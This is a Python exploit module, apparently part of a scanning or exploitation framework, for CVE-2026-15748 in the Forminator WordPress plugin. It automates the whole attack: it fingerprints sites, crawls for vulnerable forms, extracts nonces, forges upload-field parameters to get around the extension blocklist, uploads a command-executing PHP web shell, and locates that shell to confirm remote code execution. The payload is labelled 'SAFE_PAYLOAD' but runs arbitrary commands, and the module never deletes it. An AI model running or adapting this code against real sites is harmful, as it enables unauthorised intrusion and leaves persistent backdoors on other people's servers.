# function/cve_2026_15748.py
"""
CVE-2026-15748 — Forminator Forms <= 1.56.1
Unauthenticated Arbitrary File Upload via Forged Upload Field Configuration

Two flaws chained:

  1. `return` key injection (front-action.php set_field_data):
     POST data with a truthy 'return' key is added directly to
     field_data_array without validation, with attacker-controlled
     field_type and field_array. Patch: unset($field_data['return']).

  2. Blocklist bypass via additional-type MIME mapping (upload.php):
     additional-type='ph(p)|text/x-php' is parsed by
     get_additional_file_mime_types() into ['ph(p)' => 'text/x-php'].
       - Extension check: 'ph(p)' used as regex matches .php, but
         exact-match blocklist doesn't match 'ph(p)' against 'php'.
       - MIME check: check_mime_type() adds 'text/x-php' to WP's
         upload_mimes filter, so wp_check_filetype_and_ext() accepts
         the real MIME type detected by finfo.
     Patch: blocklist normalizes keys with preg_replace('/[^a-z0-9]/','').

PoC author: 0x4cr

Notes / changes vs. original PoC:
    - Original PoC calls sys.exit(1) on every failure; this returns errors
      so main.py can continue.
    - Filename is randomised (wpx_<rand>.php). Forminator prepends a random
      12-char prefix, so the final filename is unknown — verification finds
      the file via the marker string, not the filename.
    - Payload uses ?c= command exec (instead of phpinfo()) plus a marker.
    - verify_only=True skips exploitation and only looks for an existing
      uploaded file.

Contract: exploit(target, **kwargs) -> dict
    success (bool)  -- uploaded OR rce
    rce     (bool)  -- marker present AND <?php absent (parsed)
    details['shell_url'] -- URL of the uploaded file (only if found)
"""

import io
import re
import random
import string
from typing import Optional, List, Dict, Tuple
from urllib.parse import urljoin

try:
    import requests
    _HAS_REQUESTS = True
except ImportError:
    _HAS_REQUESTS = False

try:
    import urllib3
    urllib3.disable_warnings()
except Exception:
    pass


# ─── constants ───

VULN_ID   = "CVE-2026-15748"
VULN_NAME = "Forminator Unauthenticated File Upload RCE"
DEFAULT_TIMEOUT = 15

BOUNDARY = "----FormBoundaryCVE202615748"

MARKER = "CVE-2026-15748-PoC-Verified"
SAFE_PAYLOAD = (
    '<?php echo "' + MARKER + '"; '
    'if(isset($_GET["c"])){system($_GET["c"]);} ?>'
)

WP_FORMS_INDICATORS = (
    "/wp-content/plugins/forminator/",
    "forminator-custom-form",
    "forminator_submit_form",
)

UPLOAD_DIR_PATTERN = r'/wp-content/uploads/forminator/(\d+_[a-f0-9]+)/'


# ─── helpers ───

def _rand_name(n=8):
    return "wpx_" + "".join(random.choices(string.ascii_lowercase + string.digits, k=n)) + ".php"


def _normalize_base(target: str) -> Optional[str]:
    if not target:
        return None
    t = target.strip().rstrip("/")
    if not t.startswith(("http://", "https://")):
        t = "https://" + t
    return t


def _mk_session(timeout: int) -> requests.Session:
    if not _HAS_REQUESTS:
        raise RuntimeError("requests library not installed")
    s = requests.Session()
    s.headers.update({"User-Agent": "wpx-cve-2026-15748"})
    s.verify = False
    s.request_timeout = timeout
    return s


def _is_wordpress(s, base: str, timeout: int) -> bool:
    try:
        r = s.get(base, timeout=timeout)
    except requests.RequestException:
        return False
    body = r.text.lower()
    return "wp-content" in body or "wordpress" in body


def _detect_forminator(s, base: str, timeout: int) -> Tuple[bool, Optional[str], Optional[str]]:
    """Return (detected, version, error)."""
    try:
        r = s.get(base, timeout=timeout)
    except requests.RequestException as e:
        return False, None, "homepage fetch failed: %s" % e

    matched = False
    for ind in WP_FORMS_INDICATORS:
        if ind in r.text:
            matched = True
            break
    if not matched:
        try:
            rr = s.get(urljoin(base, "/wp-content/plugins/forminator/readme.txt"),
                       timeout=timeout)
            if rr.status_code != 200 or "forminator" not in rr.text.lower():
                return False, None, "forminator not detected"
        except requests.RequestException as e:
            return False, None, "readme fetch failed: %s" % e

    version = None
    for line in (r.text or "").splitlines():
        if "stable tag:" in line.lower():
            version = line.split(":", 1)[1].strip()
            break

    # tuple compare for "1.56.10" vs "1.56.1"
    if version:
        try:
            parts = [int(x) for x in re.findall(r"\d+", version)[:3]]
            while len(parts) < 3:
                parts.append(0)
            if tuple(parts) > (1, 56, 1):
                return False, version, "version %s > 1.56.1 (patched)" % version
        except Exception:
            pass
    return True, version, None


def _crawl_forms(s, base: str, timeout: int, max_crawl: int) -> List[str]:
    try:
        r = s.get(base, timeout=timeout)
    except requests.RequestException:
        return []
    links = re.findall(r'href=["\']([^"\']*)["\']', r.text)
    internal = set()
    for link in links:
        full = urljoin(base + "/", link)
        if full.startswith(base) and "#" not in full:
            internal.add(full)
    internal.add(base)

    candidates = []
    for page_url in list(internal)[:max_crawl]:
        try:
            rr = s.get(page_url, timeout=timeout)
        except requests.RequestException:
            continue
        if "forminator-custom-form" not in rr.text:
            continue
        has_upload = bool(
            re.search(r'type=["\']file["\']', rr.text)
            or "forminator-upload" in rr.text
            or "upload-field" in rr.text
        )
        has_select = bool(
            re.search(r'class="[^"]*forminator-select', rr.text)
            or "select-field" in rr.text
        )
        if has_upload and has_select:
            candidates.append(page_url)
    return candidates


def _extract_form_data(s, page_url: str, base: str, timeout: int) -> Tuple[Optional[Dict], Optional[str]]:
    try:
        r = s.get(page_url, timeout=timeout)
    except requests.RequestException as e:
        return None, "page fetch failed: %s" % e
    html = r.text

    fm = (re.search(r'name=["\']form_id["\']\s+value=["\'](\d+)["\']', html)
          or re.search(r'data-form-id=["\'](\d+)["\']', html)
          or re.search(r'"forminator_form_id"\s*:\s*"?(\d+)"?', html))
    if not fm:
        return None, "could not extract form ID"
    form_id = fm.group(1)

    nm = (re.search(r'id=["\']forminator_nonce["\']\s+name=["\']forminator_nonce["\']\s+value=["\']([^"\']+)["\']', html)
          or re.search(r'name=["\']forminator_nonce["\']\s+value=["\']([^"\']+)["\']', html)
          or re.search(r'name=["\']_forminator_nonce["\']\s+value=["\']([^"\']+)["\']', html))
    nonce = nm.group(1) if nm else None
    if not nonce:
        try:
            rr = s.post(urljoin(base, "/wp-admin/admin-ajax.php"),
                        data={"action": "forminator_get_nonce", "form_id": form_id},
                        timeout=timeout)
            j = rr.json() if rr.status_code == 200 else {}
            if j.get("success") and j.get("data"):
                nonce = j["data"]
        except Exception:
            pass
    if not nonce:
        return None, "could not extract nonce"

    pm = re.search(r'name=["\']page_id["\']\s+value=["\']([^"\']+)["\']', html)
    page_id = pm.group(1) if pm else ""

    um = re.search(r'name=["\']([^"\']*upload[^"\']*)["\']', html, re.I)
    sm = re.search(r'<select[^>]+name=["\']([^"\']*select[^"\']*)["\']', html, re.I)
    upload_name = um.group(1) if um else "upload-1"
    select_name = sm.group(1) if sm else "select-1"

    return {
        "form_id": form_id, "nonce": nonce, "page_id": page_id,
        "upload_field": upload_name, "select_field": select_name,
        "_page_url": page_url,
    }, None


def _build_body(form_data: Dict, forged_fields: List[Tuple[str, str]],
                php_field_name: str, filename: str) -> bytes:
    body = io.BytesIO()

    def add_field(name, value):
        body.write(("--" + BOUNDARY + "\r\n").encode())
        body.write(('Content-Disposition: form-data; name="%s"\r\n\r\n' % name).encode())
        body.write((str(value) + "\r\n").encode())

    def add_file(name, fname, content, ctype):
        body.write(("--" + BOUNDARY + "\r\n").encode())
        body.write(
            ('Content-Disposition: form-data; name="%s"; filename="%s"\r\n'
             % (name, fname)).encode()
        )
        body.write(("Content-Type: %s\r\n\r\n" % ctype).encode())
        body.write(content)
        body.write(b"\r\n")

    add_field("action", "forminator_submit_form_custom-forms")
    add_field("form_id", form_data["form_id"])
    add_field("forminator_nonce", form_data["nonce"])
    add_field("page_id", form_data.get("page_id", ""))
    add_field("form_type", "default")
    add_field("current_url", "%s/?page_id=%s" % (form_data.get("_page_url", ""),
                                                 form_data.get("page_id", "")))
    add_field("render_id", "0")

    for k, v in forged_fields:
        add_field(k, v)

    # placeholder so Forminator sees a real file in the upload field first
    add_file(form_data["upload_field"], "placeholder.jpg",
             b"\xff\xd8\xff\xe0\x00\x10JFIF", "image/jpeg")

    add_file(php_field_name, filename, SAFE_PAYLOAD.encode(),
             "application/octet-stream")

    body.write(("--" + BOUNDARY + "--\r\n").encode())
    return body.getvalue()


def _try_vectors(s, base: str, form_data: Dict, filename: str,
                 timeout: int) -> Tuple[Optional[str], Optional[str]]:
    """Return (vector_desc, error)."""
    ajax_url = urljoin(base, "/wp-admin/admin-ajax.php")
    select_name = form_data["select_field"]

    vectors = [
        ("additional-type=ph(p)|text/x-php",
         "ph(p)|text/x-php"),
        ("additional-type=ph(p)|text/plain",
         "ph(p)|text/plain"),
        ("additional-type=ph(p)|application/x-httpd-php",
         "ph(p)|application/x-httpd-php"),
    ]

    headers = {"Content-Type": "multipart/form-data; boundary=" + BOUNDARY}

    for desc, atype in vectors:
        forged = [
            ("%s[return]" % select_name, "1"),
            ("%s[name]" % select_name, select_name),
            ("%s[field_type]" % select_name, "upload"),
            ("%s[field_array][element_id]" % select_name, select_name),
            ("%s[field_array][type]" % select_name, "upload"),
            ("%s[field_array][custom-files]" % select_name, "1"),
            ("%s[field_array][filetypes][]" % select_name, "ph(p)"),
            ("%s[field_array][additional-type]" % select_name, atype),
            ("%s[field_array][file-type]" % select_name, "single"),
            ("%s[field_array][upload-limit]" % select_name, "10"),
            ("%s[field_array][filesize]" % select_name, "MB"),
        ]
        payload = _build_body(form_data, forged, select_name, filename)

        try:
            r = s.post(ajax_url, data=payload, headers=headers, timeout=timeout)
        except requests.RequestException as e:
            return None, "vector %r: request failed: %s" % (desc, e)

        if r.status_code == 500:
            return desc, None
        if r.status_code == 200:
            try:
                j = r.json()
            except ValueError:
                return desc, None
            if j.get("success"):
                return desc, None
            # keep trying other vectors
    return None, "all vectors exhausted"


def _discover_upload_dir(s, base: str, form_id: str,
                         page_url: Optional[str], timeout: int) -> Optional[str]:
    sources = [p for p in (page_url, base) if p]
    for src in sources:
        try:
            r = s.get(src, timeout=timeout)
        except requests.RequestException:
            continue
        for hit in re.findall(UPLOAD_DIR_PATTERN, r.text):
            if not form_id or hit.startswith(form_id + "_"):
                return "/wp-content/uploads/forminator/%s/uploads/" % hit
    if form_id:
        return "/wp-content/uploads/forminator/%s/uploads/" % form_id
    return None


def _check_file(s, url: str, timeout: int) -> Tuple[str, str]:
    """Return (state, info). state: 'exec' | 'raw' | 'none'."""
    try:
        r = s.get(url, timeout=timeout)
    except requests.RequestException as e:
        return "none", "fetch error: %s" % e
    if r.status_code != 200:
        return "none", "http %d" % r.status_code
    body = r.content.decode("utf-8", errors="replace")
    if MARKER not in body:
        return "none", "marker missing"
    if "<?php" in body.lower():
        return "raw", "raw php (not parsed)"
    return "exec", "executed (marker present)"


def _verify_upload(s, base: str, form_data: Optional[Dict],
                   filename: str, timeout: int) -> Tuple[Optional[str], str]:
    """Return (shell_url_or_None, info)."""
    form_id = (form_data or {}).get("form_id", "")
    page_url = (form_data or {}).get("_page_url")

    upload_dir = _discover_upload_dir(s, base, form_id, page_url, timeout)
    if upload_dir:
        dir_url = urljoin(base + "/", upload_dir.lstrip("/"))
        try:
            r = s.get(dir_url, timeout=timeout)
            if r.status_code == 200:
                for match in re.findall(
                    r'href=["\']([^"\']*%s)["\']' % re.escape(filename),
                    r.text,
                ):
                    candidate = urljoin(dir_url, match)
                    state, _ = _check_file(s, candidate, timeout)
                    if state != "none":
                        return candidate, state
        except requests.RequestException:
            pass

    # REST media fallback
    try:
        r = s.get(urljoin(base, "/wp-json/wp/v2/media?per_page=10&orderby=date&order=desc"),
                  timeout=timeout)
        if r.status_code == 200:
            for item in r.json():
                src = item.get("source_url", "")
                if MARKER in (item.get("description", {}) or {}).get("rendered", ""):
                    state, _ = _check_file(s, src, timeout)
                    if state != "none":
                        return src, state
                if filename in src:
                    state, _ = _check_file(s, src, timeout)
                    if state != "none":
                        return src, state
    except (requests.RequestException, ValueError):
        pass

    return None, "could not locate uploaded file (forminator prepends random prefix)"


# ─── public entrypoint ───

def exploit(target, debug=False, cleanup=True, timeout=DEFAULT_TIMEOUT,
            page_url=None, form_id=None, shell_name=None,
            max_crawl=10, verify_only=False, **kwargs):
    """
    Run CVE-2026-15748 against a single target.

    Args:
        target:      base URL of the WordPress site
        debug:       verbose logging
        cleanup:     no-op (payload has no self-delete)
        timeout:     per-request timeout
        page_url:    direct URL of the page containing the vulnerable form
        form_id:     Forminator form ID (auto-detected otherwise)
        shell_name:  uploaded filename (None = random wpx_<rand>.php)
        max_crawl:   max internal pages to crawl for forms (default 10)
        verify_only: skip exploitation, only look for an existing upload

    Returns:
        dict with keys: success, rce, target, vuln, output, details, error
    """
    base_result = {
        "success": False, "rce": False,
        "target": target, "vuln": VULN_ID,
        "output": "", "details": {"shell_url": None, "uploaded": False},
        "error": None,
    }
    if not _HAS_REQUESTS:
        base_result["error"] = "requests library not installed (pip install requests)"
        return base_result

    base = _normalize_base(target)
    if not base:
        base_result["error"] = "invalid target"
        return base_result

    filename = shell_name or _rand_name()
    details = {"target": base, "shell_url": None, "uploaded": False,
               "form_id": form_id, "page_url": page_url,
               "filename": filename, "vector": None}
    rce = False
    error = None

    try:
        s = _mk_session(timeout)
    except Exception as e:
        details["error"] = "session init failed: %s" % e
        return {
            "success": False, "rce": False, "target": base,
            "vuln": VULN_ID, "output": "", "details": details,
            "error": details["error"],
        }

    try:
        if verify_only:
            url, info = _verify_upload(s, base, {"form_id": form_id or "",
                                                 "_page_url": page_url},
                                       filename, timeout)
            if url:
                details["uploaded"] = True
                details["shell_url"] = url
                state, _ = _check_file(s, url, timeout)
                rce = state == "exec"
            else:
                error = info
            raise RuntimeError(error) if error else None

        # 1. wordpress + forminator
        if not _is_wordpress(s, base, timeout):
            error = "target does not look like WordPress"
            raise RuntimeError(error)
        detected, version, derr = _detect_forminator(s, base, timeout)
        details["version"] = version
        if debug:
            print("  [detect] forminator=%s version=%s err=%s" % (detected, version, derr))
        if not detected:
            error = derr or "forminator not detected"
            raise RuntimeError(error)

        # 2. find page with vulnerable form
        if page_url:
            page = page_url
        else:
            pages = _crawl_forms(s, base, timeout, max_crawl)
            if debug:
                print("  [crawl] candidates=%s" % pages)
            if not pages:
                error = "no vulnerable form found (pass page_url=)"
                raise RuntimeError(error)
            page = pages[0]
        details["page_url"] = page

        # 3. extract metadata
        form_data, ferr = _extract_form_data(s, page, base, timeout)
        if debug:
            print("  [form] data=%s err=%s" % (form_data, ferr))
        if not form_data:
            error = ferr or "could not extract form metadata"
            raise RuntimeError(error)
        if form_id:
            form_data["form_id"] = form_id
        details["form_id"] = form_data["form_id"]

        # 4. try exploit vectors
        vector, verr = _try_vectors(s, base, form_data, filename, timeout)
        if debug:
            print("  [exploit] vector=%s err=%s" % (vector, verr))
        if not vector:
            error = verr or "all vectors exhausted"
            raise RuntimeError(error)
        details["vector"] = vector

        # 5. verify upload
        url, info = _verify_upload(s, base, form_data, filename, timeout)
        if debug:
            print("  [verify] %s -> %s" % (url, info))
        if not url:
            error = "upload requested but file not found: %s" % info
            raise RuntimeError(error)
        details["uploaded"] = True
        details["shell_url"] = url

        state, sinfo = _check_file(s, url, timeout)
        if state == "exec":
            rce = True
        elif state == "raw":
            error = "file uploaded but PHP not parsed (htaccess blocks it?)"
            raise RuntimeError(error)

    except RuntimeError as e:
        if not error:
            error = str(e)
    except Exception as e:
        error = "unexpected: %s" % e
    finally:
        try:
            s.close()
        except Exception:
            pass

    uploaded = bool(details["uploaded"])
    shell_url = details["shell_url"]
    success = bool(rce or uploaded)

    if rce:
        summary = "RCE confirmed: %s" % shell_url
    elif uploaded:
        summary = "shell written at %s (exec not confirmed)" % shell_url
    elif error:
        summary = error
    else:
        summary = "not vulnerable"

    return {
        "success": success,
        "rce": bool(rce),
        "target": base,
        "vuln": VULN_ID,
        "output": summary,
        "details": {
            "shell_url": shell_url if uploaded else None,
            "uploaded": uploaded,
            "form_id": details.get("form_id"),
            "page_url": details.get("page_url"),
            "vector": details.get("vector"),
            "filename": filename,
            "version": details.get("version"),
            "notes": (
                "Shell is command-capable (system($_GET['c'])). "
                "After RCE, execute commands via ?c=<cmd>. "
                "Note: Forminator prepends a random 12-char prefix to "
                "uploaded filenames — verification uses the marker, not "
                "the filename."
            ),
            "cleanup": "no-op (no self-delete in payload)",
        },
        "error": None if rce else error,
    }